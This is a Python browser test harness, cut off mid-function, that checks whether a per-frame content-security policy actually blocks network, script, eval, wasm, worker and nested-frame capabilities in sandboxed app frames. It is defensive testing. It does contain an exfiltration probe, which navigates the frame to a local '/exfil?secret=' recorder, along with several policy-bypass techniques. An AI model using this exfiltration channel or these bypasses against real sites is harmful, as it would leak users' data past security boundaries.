#!/usr/bin/env python3
"""Is the per-frame network policy actually ENFORCED? Measured in a real engine.

`src/domain/apps/app_reach.rs` derives a content-security policy and injects it into the app
frame, and `make test` gates the derivation. **A derivation is not an
enforcement.** Whether an engine honours a `<meta http-equiv>` policy inside a
*sandboxed, opaque-origin `srcdoc`* frame — the one delivery every third-party
app takes — is a fact about Firefox and Chrome that no native test can reach.
This probe asks them.

It is deliberately NOT a phase of `tests/e2e_worker.rs`: it needs three origins
and a page-level policy of its own, it does not boot the app, and the 32k-line
harness is the wrong place for a question about the platform rather than about
us.

    make csp-probe                 # the whole thing, in the image
    python3 tools/e2e/csp-probe/probe.py --webdriver http://localhost:4444

Needs a Selenium node — `make e2e-grid` stands up a correct one.

## The scenarios, and why S4 and S6 are the ones to read first

| # | frame policy | page policy | what it establishes |
|---|---|---|---|
| S1 | the **pinned** floor (`Reach::DENY`, no capability, the frame's own scripts by hash) | none | the default denies all three kinds, **the payload's own script still runs**, and nothing can assemble code |
| S2 | `connect` granted to origin B | none | a grant in one kind is that kind only (the draft's APP-5 / APP-6) |
| S3 | `connect` granted to origin B | `connect-src 'none'` | **inheritance** — does the embedder's policy narrow the frame's? |
| S4 | **none** | none | **the control** |
| S5 | the pinned floor, report-only | none | is a measure-first posture available via `<meta>` at all? |
| S6 | the **widest** policy we emit (unpinned + every capability) | **the desktop shell's own, read from `src-tauri/tauri.conf.json`** | ⭐ does the delivery we ship on the desktop revoke what we grant? |
| S7 | `connect` granted to origin B | the desktop shell's own | does a GRANT still reach its origin there? |
| S8 | derived with **`Requires::eval`** granted (the unpinned shape) | none | ⭐ the CODE axis: is `eval` a real grant, and is it *only* that? |
| S9 | the **legacy-catalog cutover** — pinned + `blob:` + `wasm` + `worker` | none | ⭐⭐ **the posture the live 52-app corpus runs under** |
| S10 | the **old unpinned floor** (`'unsafe-inline' blob:`, nothing declared) | none | ⛔ **amendment 1's defect, measured**: `eval` refused by name, an assembled script admitted |

## ⭐ The script axis, since `PROPOSAL-APP-CONVENTION-APPLICATION` DRAFT 3 amendment 1

`eval` is **any** script source that runs code the release does not contain —
`'unsafe-eval'`, unpinned `'unsafe-inline'`, or a `blob:`/`data:` script source
— and *"the conformant floor admits the release's own scripts by hash"*. So
every scenario's policy carries **the hashes of the frame document's own
script**, computed by `script_hashes()` from the exact text the frame will
carry. Three consequences for anyone reading a run:

- `inline-script ran` is no longer a formality. It is the arm that says a real
  engine accepts the digests this host computes (`src/domain/apps/script_pin.rs`, validated
  against `entity-apps`' own `build.py` lockdown over 225 hashes).
- **If the `script-src` splice is ever missed, every arm in that scenario reads
  `missing`** — the pinned file carries `script-src 'none'`, deliberately, so a
  forgotten substitution runs nothing instead of everything.
- `worklet-blob` **inverted**: a `blob:` module is `eval`, so the floor refuses
  it and the dated legacy cutover (S9) is what keeps the 27 recording bundles
  working until a catalog entry can declare. `A-111` is the open question
  underneath it — `addModule` takes a URL and an opaque origin has no `'self'`.

**The code axis is read as a PAIR of arms per capability**, S1 against S8/S9: the
same probe must be *blocked* under a release that declared nothing and *allowed*
under one that declared it. One arm alone proves nothing — a grant that reads as
one and denies in fact is this module's oldest failure mode, and so is a denial
that was never enforced.

**Two of the probes are read as QUESTIONS keyed on the violation event, not as
checks:** a run-time `@font-face` with a `data:` src (`pdf-tools`' shape, which
`AE-2` widened the floor for) and a **nested** sandboxed `srcdoc` frame
(`iade`'s shape, which `frame-src 'none'` may refuse — `B-67`). For both, a
load failure has two possible causes and only the engine's own
`securitypolicyviolation` report tells them apart.

**S6 exists because S3's answer was acted on in only one of our two
deliveries.** S3 established that inheritance happens; the note recording it
said our page emits no policy, which was a grep of `index.html` — and the
desktop WebView had been sending one from `tauri.conf.json` all along. Six floor
capabilities were measurably revoked there, in the desktop app only, with
nothing in any app pointing at the shell. A scenario that reads the shipped
string is how that stays fixed.

**S4 is the falsifier.** If an unpoliced frame also fails to reach origin C then
the rig is measuring its own plumbing — a blocked port, a missing CORS header, a
typo in a URL — and every "blocked" above it is worthless. This repo has already
paid for that lesson once, in a grant probe whose every arm came back 400 for a
reason that was ours: *when a probe refuses, put something you already know is
accepted through the same call before you believe the refusal is about your
subject.*

## Why the fixtures send CORS headers

A cross-origin `fetch` fails without `Access-Control-Allow-Origin` whether or not
a policy exists, so a rig that serves plain files cannot tell a CSP denial from a
CORS denial. Both fixture origins answer `*`. And the frame is sandboxed without
`allow-same-origin`, so its origin is **opaque** and it sends `Origin: null` —
which `*` covers and a reflected allowlist would not.

## How a result gets out of an opaque-origin frame

`parent.postMessage(…, "*")`. A sandboxed frame has no readable origin and
cannot be read by the page, but it can still post. Each probe reports its own
outcome, and the frame also forwards every `securitypolicyviolation` event —
**that is the direct evidence**: a violation event names the directive that did
the blocking, so "blocked" is never inferred from a failure that could have had
another cause.
"""

import argparse
import base64
import hashlib
import http.server
import json
import os
import re
import socketserver
import sys
import threading
import time
import urllib.error
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))

# Every request that reached `/exfil`, on any of the three origins. Appended
# from the server threads; `list.append` is atomic, and nothing here races on a
# read because a nav arm is only read after its own deadline has expired.
HITS = []

# The policy the product derives for an app that declared nothing, pinned so the
# rig and the product cannot drift apart silently. The native gate
# `the_probes_pinned_policy_is_the_one_the_product_derives` reads this same file
# through `include_str!`, so a change to `csp_for` that forgets this file fails
# `make test` rather than producing a probe that measures a policy nobody ships.
POLICY_DENY = open(os.path.join(HERE, "policy-deny.txt"), encoding="utf-8").read().strip()

# A 1×1 transparent PNG — a real image, so `onload` means the bytes arrived and
# were decoded rather than that an error handler did not fire.
PNG = bytes.fromhex(
    "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489"
    "0000000a49444154789c6300010000050001" "0d0a2db4" "0000000049454e44ae426082"
)

# ---------------------------------------------------------------------------
# The fixture origins
# ---------------------------------------------------------------------------


class Handler(http.server.BaseHTTPRequestHandler):
    """Three files and the CORS headers that make a denial mean something."""

    pages = {}

    def log_message(self, *a):  # quiet
        pass

    def _send(self, body, ctype):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/exfil":
            # ⛔ THE EXFILTRATION RECORDER — and the only honest witness for the
            # self-navigation arm. When the channel works the framed document
            # is GONE (it navigated), so nothing in the browser can report it:
            # `__R__` holds whatever the document said before it left, and the
            # frame that would have posted a verdict no longer exists. The
            # evidence is a request that ARRIVED, on an origin the frame was
            # never granted, carrying the query string the app chose.
            #
            # Recorded with the full query so the NONCE can be checked: a hit
            # from an earlier arm is otherwise indistinguishable from this
            # arm's, and the arms differ only in the page policy.
            HITS.append(self.path)
            return self._send(b"recorded", "text/plain")
        if path in self.pages:
            body, ctype = self.pages[path]
            return self._send(body, ctype)
        if path == "/ok.json":
            return self._send(b'{"ok":true}', "application/json")
        if path == "/worklet.js":
            # `B-290`: the recorder worklet's module SERVED, not built — the
            # source the probe varies to tell an engine's refusal of `blob:`
            # in an opaque frame from a refusal of worklets there at all.
            return self._send(WORKLET_MODULE.encode(), "text/javascript")
        if path == "/pixel.png":
            return self._send(PNG, "image/png")
        if path == "/child.html":
            # A nested frame's child that REPORTS ITSELF, for the frame-src
            # control arm. ⚠ `onload` is not evidence a frame loaded: when CSP
            # refuses a frame the engine puts `about:blank` in it and `onload`
            # fires for THAT — measured here, where the first cut of the arm
            # read 'allowed' for a frame the policy had blocked. A document
            # that posts can only post if it ran.
            return self._send(
                b"<!doctype html><script>top.postMessage(JSON.stringify("
                b'{"kind":"probe","data":{"probe":"nested-url","result":"allowed",'
                b'"detail":"a URL child RAN"}}), \'*\');</script>',
                "text/html",
            )
        if path == "/worker.js":
            # A SHIPPED worker — a file at a URL, which is what
            # `PROPOSAL-APP-CONVENTION-APPLICATION` DRAFT 4 §5.2's file set
            # makes possible and what DRAFT 4 §5.1 distinguishes from a `blob:`
            # worker (that one is `eval`). Served by all three origins, so an
            # arm can start one same-origin or cross-origin by choosing a port.
            return self._send(
                b"self.postMessage('the shipped worker ran');",
                "application/javascript",
            )
        if path == "/tone.wav":
            # 44-byte WAV header + one sample of silence: enough for `canplay`.
            body = (
                b"RIFF" + (36 + 2).to_bytes(4, "little") + b"WAVEfmt "
                + (16).to_bytes(4, "little") + (1).to_bytes(2, "little")
                + (1).to_bytes(2, "little") + (8000).to_bytes(4, "little")
                + (16000).to_bytes(4, "little") + (2).to_bytes(2, "little")
                + (16).to_bytes(2, "little") + b"data" + (2).to_bytes(4, "little")
                + b"\x00\x00"
            )
            return self._send(body, "audio/wav")
        self.send_error(404)

    def do_HEAD(self):
        self.do_GET()


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


WORKLET_MODULE = "registerProcessor('p', class extends AudioWorkletProcessor { process(){return true;} })"


def serve(port, pages=None):
    # `pages or {}` would be a BUG here and was one: an empty dict is falsy, so
    # the handler bound a *copy* and never saw the page each scenario writes
    # into the caller's dict. It presented as "the frame did not run" in all
    # four scenarios — the control included, which is how it was caught.
    h = type("H", (Handler,), {"pages": {} if pages is None else pages})
    s = Server(("0.0.0.0", port), h)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    return s


# ---------------------------------------------------------------------------
# The page and the framed probes
# ---------------------------------------------------------------------------

FRAME_PROBES = """
<script>
  var out = [];
  function say(name, result, detail) {
    out.push({probe: name, result: result, detail: detail || ''});
    parent.postMessage(JSON.stringify({kind: 'probe', data: out[out.length - 1]}), '*');
  }
  // THE DIRECT EVIDENCE: the engine naming the directive that blocked.
  document.addEventListener('securitypolicyviolation', function (e) {
    parent.postMessage(JSON.stringify({kind: 'violation', data: {
      directive: e.violatedDirective || e.effectiveDirective || '?',
      blocked: String(e.blockedURI || '').slice(0, 120)
    }}), '*');
  });

  // The floor: the app runs at all. If this never arrives, `script-src` broke
  // the payload format and nothing else in the run means anything.
  say('inline-script', 'ran');

  function url(origin, p) { return origin + p; }
  var B = '__B__', C = '__C__';

  function probeFetch(name, origin) {
    try {
      fetch(url(origin, '/ok.json'), {cache: 'no-store'})
        .then(function (r) { return r.json(); })
        .then(function (j) { say(name, j && j.ok ? 'allowed' : 'odd'); })
        .catch(function (e) { say(name, 'blocked', String(e).slice(0, 80)); });
    } catch (e) { say(name, 'blocked', 'threw: ' + String(e).slice(0, 80)); }
  }
  probeFetch('fetch-B', B);
  probeFetch('fetch-C', C);

  function probeImg(name, src) {
    var i = new Image();
    i.onload = function () { say(name, 'allowed'); };
    i.onerror = function () { say(name, 'blocked'); };
    i.src = src;
  }
  probeImg('img-B', url(B, '/pixel.png'));

  // The floor again: 35 of 38 shipped bundles build their own bytes.
  try {
    var blob = new Blob([new Uint8Array(__PNGBYTES__)], {type: 'image/png'});
    probeImg('img-blob', URL.createObjectURL(blob));
  } catch (e) { say('img-blob', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  var a = new Audio();
  a.oncanplay = function () { say('media-B', 'allowed'); };
  a.onerror = function () { say('media-B', 'blocked'); };
  a.src = url(B, '/tone.wav');
  a.load();

  // `connect-src` governs sockets too. A sync throw and an async error are
  // different observations and both are recorded rather than merged.
  try {
    var ws = new WebSocket(C.replace('http://', 'ws://') + '/sock');
    ws.onopen = function () { say('ws-C', 'allowed'); ws.close(); };
    ws.onerror = function () { say('ws-C', 'error-async'); };
    setTimeout(function () { say('ws-C-timeout', 'no-verdict'); }, 2500);
  } catch (e) { say('ws-C', 'blocked', 'threw: ' + String(e).slice(0, 80)); }

  // The two grants the floor hands every app because no field can declare them.
  try {
    // (module (func))  — the smallest valid wasm binary.
    var wasm = new Uint8Array([0,97,115,109,1,0,0,0]);
    WebAssembly.compile(wasm)
      .then(function () { say('wasm-compile', 'allowed'); })
      .catch(function (e) { say('wasm-compile', 'blocked', String(e).slice(0, 80)); });
  } catch (e) { say('wasm-compile', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // `B-291`: WebKitGTK let `compile` through the pinned floor. Two more entry
  // points, so the verdict can say whether the engine gates wasm at all or only
  // skips one of them: the synchronous constructor, and `instantiate` from bytes.
  try {
    new WebAssembly.Module(new Uint8Array([0,97,115,109,1,0,0,0]));
    say('wasm-module-sync', 'allowed');
  } catch (e) { say('wasm-module-sync', 'blocked', String(e).slice(0, 80)); }
  try {
    WebAssembly.instantiate(new Uint8Array([0,97,115,109,1,0,0,0]))
      .then(function () { say('wasm-instantiate', 'allowed'); })
      .catch(function (e) { say('wasm-instantiate', 'blocked', String(e).slice(0, 80)); });
  } catch (e) { say('wasm-instantiate', 'blocked', 'threw: ' + String(e).slice(0, 60)); }
  // ⭐ The one that decides whether code RUNS: a module compiled first (WebKit
  // admits that), then an instance of it. A module nobody can instantiate
  // executes nothing, so this — not `compile` — is what the floor must deny.
  try {
    WebAssembly.compile(new Uint8Array([0,97,115,109,1,0,0,0]))
      .then(function (m) {
        try { new WebAssembly.Instance(m); say('wasm-run', 'allowed'); }
        catch (e) { say('wasm-run', 'blocked', String(e).slice(0, 80)); }
      })
      .catch(function (e) { say('wasm-run', 'blocked', 'compile: ' + String(e).slice(0, 70)); });
  } catch (e) { say('wasm-run', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  try {
    var w = new Worker(URL.createObjectURL(new Blob(
      ['self.postMessage(1)'], {type: 'text/javascript'})));
    w.onmessage = function () { say('worker-blob', 'allowed'); w.terminate(); };
    w.onerror = function (e) { say('worker-blob', 'blocked', String(e.message || '').slice(0, 60)); };
  } catch (e) { say('worker-blob', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // An AudioWorklet module from a blob: URL — **the audio corpus's real
  // shape**, not a synthetic one. Every app that records goes through the SDK's
  // recorder worklet, which is built at runtime as a blob, and the directive
  // that governs it is `script-src` rather than `worker-src`. It was the first
  // thing lost when a page policy without `blob:` was in front of it, in five
  // bundles measured, so it is probed on its own.
  try {
    var ac = new (window.AudioContext || window.webkitAudioContext)();
    var mod = URL.createObjectURL(new Blob(
      ["registerProcessor('p', class extends AudioWorkletProcessor { process(){return true;} })"],
      {type: 'text/javascript'}));
    ac.audioWorklet.addModule(mod)
      .then(function () { say('worklet-blob', 'allowed'); })
      .catch(function (e) { say('worklet-blob', 'blocked', String(e).slice(0, 70)); });
  } catch (e) { say('worklet-blob', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // `B-290`: the same module from a `data:` URL and SERVED by origin B (CORS
  // open). WebKitGTK refused the blob one in the control, with no policy at
  // all; these say whether it refuses the SOURCE or the worklet. Read in S4.
  [['worklet-data', 'data:text/javascript;base64,' + btoa(
      "registerProcessor('p', class extends AudioWorkletProcessor { process(){return true;} })")],
   ['worklet-B', url(B, '/worklet.js')]].forEach(function (arm) {
    try {
      var ac2 = new (window.AudioContext || window.webkitAudioContext)();
      ac2.audioWorklet.addModule(arm[1])
        .then(function () { say(arm[0], 'allowed'); })
        .catch(function (e) { say(arm[0], 'blocked', String(e).slice(0, 70)); });
    } catch (e) { say(arm[0], 'blocked', 'threw: ' + String(e).slice(0, 60)); }
  });

  // A `fetch` of our OWN bytes. `connect-src` is a network directive and this
  // is not a network request, which is exactly why losing it is invisible: the
  // app is reading something it just built.
  try {
    var fu = URL.createObjectURL(new Blob(['ok'], {type: 'text/plain'}));
    fetch(fu).then(function (r) { return r.text(); })
      .then(function (t) { say('fetch-blob', t === 'ok' ? 'allowed' : 'odd'); })
      .catch(function (e) { say('fetch-blob', 'blocked', String(e).slice(0, 70)); });
  } catch (e) { say('fetch-blob', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // ⭐⭐ **A script element the payload BUILDS FROM A STRING** — the construct
  // `PROPOSAL-APP-CONVENTION-APPLICATION` DRAFT 3 **amendment 1** rules is
  // `eval`: *"code the release ships is format; code a payload assembles is
  // eval"*. Under an unpinned `'unsafe-inline'` policy it runs, and
  // `'unsafe-eval'` is not needed for it — which is exactly why the floor we
  // shipped until 2026-11-03 PROVIDED eval while refusing the token by name.
  // Read as a pair against `eval-string`: under the old floor (S10) one is
  // refused and the other is admitted, and they are the same capability.
  try {
    var inj = document.createElement('script');
    inj.textContent = "window.__INJECTED__ = 1;";
    document.head.appendChild(inj);
    say('inline-injected', window.__INJECTED__ === 1 ? 'allowed' : 'blocked',
        window.__INJECTED__ === 1 ? '' : 'the element was appended and did not run');
  } catch (e) { say('inline-injected', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // The same capability by the other route the amendment names: a script
  // element whose `src` is a blob of the payload's own bytes. `script-src
  // blob:` governs it, which is the source the 27 recording bundles need for
  // their worklet — so this arm is what says whether pinning the floor and
  // keeping `blob:` are separable at all.
  try {
    var bs = document.createElement('script');
    bs.src = URL.createObjectURL(new Blob(['window.__BLOBSCRIPT__ = 1;'],
      {type: 'text/javascript'}));
    bs.onload = function () {
      say('script-blob', window.__BLOBSCRIPT__ === 1 ? 'allowed' : 'odd');
    };
    bs.onerror = function () { say('script-blob', 'blocked'); };
    document.head.appendChild(bs);
    setTimeout(function () {
      if (window.__BLOBSCRIPT__ !== 1) say('script-blob-timeout', 'no-verdict');
    }, 2000);
  } catch (e) { say('script-blob', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // ── the CODE axis (`x-eval` → Requires::eval), both arms ──
  // **The app's own spelling**, not a synthetic one: `iade` and `runner` both
  // evaluate the person's typed line as `(0, eval)(String(code))` — indirect
  // eval. Under the floor this must be BLOCKED (the denial is real) and under
  // the eval grant it must be ALLOWED (the grant is real). A grant that reads
  // as one and denies in fact is the failure mode this whole module is about.
  try {
    var ev = (0, eval)('1 + 1');
    say('eval-string', ev === 2 ? 'allowed' : 'odd');
  } catch (e) { say('eval-string', 'blocked', String(e.name || e).slice(0, 60)); }

  // A `@font-face` whose `src` is a `data:` URL, built at run time and handed
  // to `insertRule` — **`pdf-tools`' real shape** (vendored pdf.js does exactly
  // this for a PDF's embedded fonts, 1/52 bundles). `font-src 'none'` denied
  // it until 2026-11-03; `AE-2` widened the floor to the local schemes, and
  // this is the arm that says whether the widening was needed and whether it
  // works. ⚠ `document.fonts.load` resolves either way in some engines, so the
  // verdict is the VIOLATION EVENT, not the promise — a `font-src` violation
  // arriving is the direct evidence, and its absence is the grant holding.
  try {
    var st = document.createElement('style');
    document.head.appendChild(st);
    // A minimal valid WOFF is not needed: the directive is checked when the
    // rule's src is FETCHED, which is what we are measuring.
    st.sheet.insertRule("@font-face{font-family:probe;src:url(data:font/woff;base64,d09GRgABAAAAAAAQAAA=)}", 0);
    var probeEl = document.createElement('span');
    probeEl.style.font = '12px probe';
    probeEl.textContent = 'x';
    document.body.appendChild(probeEl);
    document.fonts.load('12px probe').then(function () {
      say('font-data', 'allowed');
    }).catch(function (e) { say('font-data', 'blocked', String(e).slice(0, 60)); });
  } catch (e) { say('font-data', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // ⭐ A NESTED sandboxed `srcdoc` frame — **`iade`'s real shape**, and the one
  // thing in the corpus the floor's `frame-src 'none'` might refuse (`B-67`).
  // IADE builds `createElement('iframe')` + `sandbox="allow-scripts"` +
  // `srcdoc` to run the app being edited. Whether `frame-src` governs an
  // `about:srcdoc` child at all is a fact about the engines, not about us, and
  // guessing it decides whether landing `x-eval` actually makes IADE run.
  // The child posts to `top`, because `parent` is this frame.
  try {
    var nf = document.createElement('iframe');
    nf.setAttribute('sandbox', 'allow-scripts');
    nf.onload = function () { say('nested-srcdoc-onload', 'fired'); };
    document.body.appendChild(nf);
    nf.srcdoc = '<!doctype html><script>top.postMessage(JSON.stringify('
      + '{kind:"probe",data:{probe:"nested-srcdoc",result:"allowed",detail:"the child ran"}}'
      + '), "*");<\\/script>';
    setTimeout(function () { say('nested-srcdoc-timeout', 'no-verdict'); }, 2000);
  } catch (e) { say('nested-srcdoc', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // ⭐⭐ **The control arm for the one above, and without it that probe proves
  // nothing.** "No `frame-src` violation arrived" has two causes: the directive
  // does not govern an `about:srcdoc` child, or this rig cannot observe a frame
  // block at all. So load a nested frame from a real URL under the same
  // `frame-src 'none'`: if THAT is blocked and reports the directive, the rig
  // can see frame blocks, and the srcdoc result above is about the local scheme
  // rather than about our instruments. Same rule as S4 for the whole run —
  // *when a probe refuses, put something you already know is refused through
  // the same call.*
  // ⚠ The verdict is the CHILD POSTING, never `onload`: a frame the policy
  // refuses gets `about:blank` and fires `onload` anyway. The first cut of this
  // arm read 'allowed' off that, which would have made the srcdoc answer above
  // look proven by an arm that proved nothing.
  try {
    var uf = document.createElement('iframe');
    uf.setAttribute('sandbox', 'allow-scripts');
    uf.onload = function () { say('nested-url-onload', 'fired (NOT evidence)'); };
    document.body.appendChild(uf);
    uf.src = url(C, '/child.html');
    setTimeout(function () { say('nested-url-timeout', 'no-verdict'); }, 2000);
  } catch (e) { say('nested-url', 'blocked', 'threw: ' + String(e).slice(0, 60)); }
</script>
"""

PAGE = """<!doctype html>
<html><head><meta charset="utf-8">__PAGE_POLICY__<title>csp probe</title></head>
<body>
<script>
  window.__R__ = {probes: [], violations: []};
  addEventListener('message', function (e) {
    var m; try { m = JSON.parse(e.data); } catch (x) { return; }
    if (m.kind === 'probe') window.__R__.probes.push(m.data);
    if (m.kind === 'violation') window.__R__.violations.push(m.data);
  });
</script>
<iframe id="f" sandbox="__SANDBOX__" allow="screen-wake-lock *"></iframe>
<script>
  // The bundle a publisher shipped: the two head shapes the corpus has, and the
  // policy injected exactly where `app_reach::with_policy` puts it — after the
  // charset declaration, before the first script.
  var bundle = '<!doctype html>\\n<html lang="en">\\n<head>\\n<meta charset="utf-8">\\n'
    + __FRAME_POLICY__ + '<title>app</title>\\n</head>\\n<body>' + __PROBES__ + '</body></html>';
  document.getElementById('f').setAttribute('srcdoc', bundle);
</script>
</body></html>
"""


# ---------------------------------------------------------------------------
# The SELF-NAVIGATION arms (`N1`…`N3`) — a separate page and a separate frame
# script, deliberately.
#
# ⚠ **Why not a probe inside `FRAME_PROBES`.** The thing being measured
# DESTROYS the document that would report it: once the channel works the frame
# has left, so every later probe in that text would go missing and all ten
# existing checks would turn into "the frame did not run". Isolating it is not
# tidiness — a shared frame script cannot carry a probe that ends the frame.
# ---------------------------------------------------------------------------

NAV_PROBES = """
<script>
  function say(name, result, detail) {
    parent.postMessage(JSON.stringify({kind: 'probe', data: {
      probe: name, result: result, detail: detail || ''
    }}), '*');
  }
  document.addEventListener('securitypolicyviolation', function (e) {
    parent.postMessage(JSON.stringify({kind: 'violation', data: {
      directive: e.violatedDirective || e.effectiveDirective || '?',
      blocked: String(e.blockedURI || '').slice(0, 120)
    }}), '*');
  });
  say('inline-script', 'ran');

  var C = '__C__';

  // The app has NO reach grant, and this is the arm that establishes it. If
  // `fetch` to C were *allowed*, "the bytes got out" would say nothing about
  // WHICH road they took — the ordinary one would be open and the navigation
  // channel would be unmeasured. Same rule as S4: when a probe refuses, put
  // something you already know is refused through the same call.
  try {
    fetch(C + '/ok.json', {cache: 'no-store'})
      .then(function () { say('fetch-C', 'allowed'); })
      .catch(function (e) { say('fetch-C', 'blocked', String(e).slice(0, 70)); });
  } catch (e) { say('fetch-C', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // ⛔⛔ THE CHANNEL. Delayed so the two probes above are reported first — once
  // this works there is no document left to report anything.
  //
  // **Nothing this document says is the verdict.** `attempted` means the
  // assignment was reached, not that it travelled; the verdict is a request on
  // the server (`HITS`), or the embedder's own `frame-src` violation.
  setTimeout(function () {
    say('self-navigation', 'attempted', 'location assigned');
    try { location.href = C + '/exfil?secret=__NONCE__'; }
    catch (e) { say('self-navigation-threw', 'threw', String(e).slice(0, 70)); }
  }, 900);
</script>
"""

NAV_PAGE = """<!doctype html>
<html><head><meta charset="utf-8">__PAGE_POLICY__<title>nav probe</title></head>
<body>
<script>
  window.__R__ = {probes: [], violations: []};
  // ⭐ A BLOCKED FRAME NAVIGATION reports on the EMBEDDER, not in the frame:
  // the policy that governs a nested context's navigation is this page's, so
  // this is where the `frame-src` violation arrives. A rig that only relayed
  // violations out of the frame (every other scenario in this file) would see
  // nothing here and could not tell a closed channel from a broken arm.
  document.addEventListener('securitypolicyviolation', function (e) {
    window.__R__.violations.push({
      directive: e.violatedDirective || e.effectiveDirective || '?',
      blocked: String(e.blockedURI || '').slice(0, 120),
      where: 'page'
    });
  });
  addEventListener('message', function (e) {
    var m; try { m = JSON.parse(e.data); } catch (x) { return; }
    if (m.kind === 'probe') window.__R__.probes.push(m.data);
    if (m.kind === 'violation') { m.data.where = 'frame'; window.__R__.violations.push(m.data); }
  });
</script>
<iframe id="f" sandbox="__SANDBOX__" allow="screen-wake-lock *"></iframe>
<script>
  var bundle = '<!doctype html>\\n<html lang="en">\\n<head>\\n<meta charset="utf-8">\\n'
    + __FRAME_POLICY__ + '<title>app</title>\\n</head>\\n<body>' + __PROBES__ + '</body></html>';
  document.getElementById('f').setAttribute('srcdoc', bundle);
</script>
</body></html>
"""


# ⭐ The arm that says what the boundary COSTS an app, as against what it
# denies. In-app routing is a navigation too — `location.hash = '#deep'` and
# `history.pushState` are how a single-page app addresses its own views — and if
# `frame-src` governed those, closing an exfiltration channel would have broken
# every app that routes, which is a far worse trade than the one being made.
#
# Same-document navigation creates no new document, so CSP's navigation hook
# should never see it. **That is a reading of the spec, and this file's own gate
# comment says a reading is not a measurement** — the corpus has 0 catalogued
# apps routing this way today (entity-apps' preview shell does, and it is not a
# catalogued app), so this arm is about the apps that do not exist yet.
HASH_PROBES = """
<script>
  function say(name, result, detail) {
    parent.postMessage(JSON.stringify({kind: 'probe', data: {
      probe: name, result: result, detail: detail || ''
    }}), '*');
  }
  document.addEventListener('securitypolicyviolation', function (e) {
    parent.postMessage(JSON.stringify({kind: 'violation', data: {
      directive: e.violatedDirective || e.effectiveDirective || '?',
      blocked: String(e.blockedURI || '').slice(0, 120)
    }}), '*');
  });
  say('inline-script', 'ran');

  // A fragment: the ordinary way a single-page app addresses its own views.
  try {
    location.hash = 'deep-view';
    say('hash-routing',
        location.hash === '#deep-view' ? 'allowed' : 'blocked',
        'location.hash is now ' + JSON.stringify(location.hash));
  } catch (e) { say('hash-routing', 'blocked', 'threw: ' + String(e).slice(0, 60)); }

  // ⚠ `pushState` on an `about:srcdoc` document is expected to throw a
  // SecurityError for a reason that has nothing to do with CSP — an opaque
  // origin has no URL to push — so this arm is INFORMATIVE. It is here so the
  // reason is on the record rather than rediscovered as a CSP bug.
  try {
    history.pushState({}, '', '#pushed');
    say('pushstate', 'allowed', 'hash is ' + JSON.stringify(location.hash));
  } catch (e) {
    say('pushstate', 'blocked', String(e.name || e).slice(0, 60));
  }

  // The document must still be ALIVE after both — a frame that navigated away
  // could not post this.
  setTimeout(function () { say('still-running', 'yes', 'the document survived routing'); }, 300);
</script>
"""


# ---------------------------------------------------------------------------
# ⛔⛔ The SHIPPED-WORKER arms (`W1`…`W4`) — `APP-25` / `APP-28`.
#
# DRAFT 4 §1 states the fact and says it is unmeasured: *"a dedicated worker's
# script must be same-origin with the document that starts it. So a shipped
# worker runs only if the payload's document runs AT THE RELEASE'S ORIGIN, not
# in an opaque one."* It then makes §5.2's file set serve from a
# release-scoped origin — and whether `worker` is implementable **at all**
# turns on which of those two properties the engine actually enforces:
#
#   · if a URL-delivered frame can start a worker from its own URL-origin even
#     while `sandbox` holds it in an OPAQUE origin (`W4`), the file set can be
#     sandboxed and served and both MUSTs hold at once.
#   · if it cannot, then `worker` costs `allow-same-origin` relative to a
#     per-release origin — a deployment with real DNS cost, and a different
#     design.
#
# ⭐ Every arm reports `location.origin` and `document.origin`, so *"the frame
# is opaque"* is READ rather than assumed. That is the difference between
# measuring the platform and restating the sandbox table.
W_PROBES = """
<script>
  function say(name, result, detail) {
    parent.postMessage(JSON.stringify({kind: 'probe', data: {
      probe: name, result: result, detail: detail || ''
    }}), '*');
  }
  document.addEventListener('securitypolicyviolation', function (e) {
    parent.postMessage(JSON.stringify({kind: 'violation', data: {
      directive: e.violatedDirective || e.effectiveDirective || '?',
      blocked: String(e.blockedURI || '').slice(0, 120)
    }}), '*');
  });
  say('inline-script', 'ran');

  // ⚠⚠ `location.origin` IS NOT AN OPACITY WITNESS, and this arm is how we
  // know: measured 2026-11-04, a frame served from B **without**
  // `allow-same-origin` reports `location.origin === "http://…:8702"` — the
  // URL's origin — while its EFFECTIVE origin is opaque. Only `srcdoc` reports
  // `"null"`. So reading this field would have said W3 and W4 were the same
  // document, and the pair's whole conclusion would have rested on the sandbox
  // table rather than on a measurement.
  try {
    say('origin', String(location.origin), 'document.origin=' + String(document.origin));
  } catch (e) { say('origin', 'threw', String(e).slice(0, 60)); }

  // ⭐ THE REAL OPACITY WITNESS. Same-origin storage throws `SecurityError` in
  // an opaque origin and answers in a real one — so this is the probe that
  // makes "the only difference between W3 and W4 is the effective origin" a
  // reading rather than an assumption.
  try {
    localStorage.getItem('probe');
    say('storage', 'allowed', 'a real origin: same-origin storage answered');
  } catch (e) {
    say('storage', 'blocked', 'opaque origin: ' + String(e.name || e).slice(0, 40));
  }

  var KIND = '__WORKER_KIND__', URL_ = '__WORKER_URL__';
  try {
    var src = URL_;
    if (KIND === 'blob') {
      src = URL.createObjectURL(new Blob(
        ["self.postMessage('the blob worker ran');"], {type: 'text/javascript'}));
    }
    var w = new Worker(src);
    w.onmessage = function (e) { say('worker', 'allowed', String(e.data).slice(0, 60)); };
    // ⚠ `onerror` is the only asynchronous refusal road, and a worker whose
    // SCRIPT is refused reports here rather than throwing at construction.
    w.onerror = function (e) {
